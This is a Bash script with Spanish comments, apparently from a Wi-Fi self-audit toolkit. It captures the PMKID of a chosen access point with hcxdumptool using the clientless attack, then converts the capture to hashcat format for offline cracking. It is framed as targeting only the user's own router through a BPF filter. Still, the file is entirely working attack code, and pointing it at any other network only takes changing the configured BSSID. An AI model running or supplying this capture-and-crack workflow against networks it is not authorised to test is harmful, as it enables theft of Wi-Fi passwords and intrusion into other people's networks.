#!/usr/bin/env bash
# =============================================================================
#  01-captura-pmkid.sh — Captura el PMKID / handshake de TU router
# =============================================================================
#  Qué hace:
#    1. Pone la TP-Link en modo monitor.
#    2. hcxdumptool pide el PMKID al router (ataque "clientless": no necesita
#       que haya nadie conectado) — con un filtro BPF para tocar SOLO tu BSSID.
#    3. Convierte la captura a formato hashcat (.hc22000) para crackear luego.
#
#  Uso:   sudo bash 01-captura-pmkid.sh [segundos]     (por defecto 120)
#  Luego, en el PC:   crackear ~/wifi-capturas/<archivo>.hc22000
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"
T=${1:-120}
cd "$CAP_DIR"
N="pmkid-$(echo "$BSSID" | tr -d ':' | tr 'A-F' 'a-f')-$(date +%Y%m%d-%H%M%S)"

info "Objetivo: $SSID ($BSSID) canal $CANAL"
info "Interfaz de ataque: $IF_ATACA — generando filtro para tocar solo tu router"
bpf_solo_objetivo "$IF_ATACA" "$N.bpf"
monitor_off "$IF_ATACA"       # hcxdumptool maneja el modo él mismo

info "Capturando hasta ${T}s (Ctrl+C para cortar antes)…"
timeout "$T" hcxdumptool -i "$IF_ATACA" -c "${CANAL}a" --bpf="$N.bpf" \
        --disable_beacon -w "$N.pcapng" || true

chown "$SUDO_USER:" "$N".* 2>/dev/null
info "Convirtiendo a formato hashcat…"
if hcxpcapngtool -o "$N.hc22000" "$N.pcapng" | grep -qE "written to 22000"; then
  ok "¡Capturado! Hash: $CAP_DIR/$N.hc22000"
  ok "Tráelo al PC y crackéalo:  scp antena:capturas/$N.hc22000 ~/wifi-capturas/ ; crackear ~/wifi-capturas/$N.hc22000"
else
  warn "No se obtuvo PMKID. Prueba de nuevo, acerca la antena o sube el tiempo."
fi
monitor_off "$IF_ATACA"
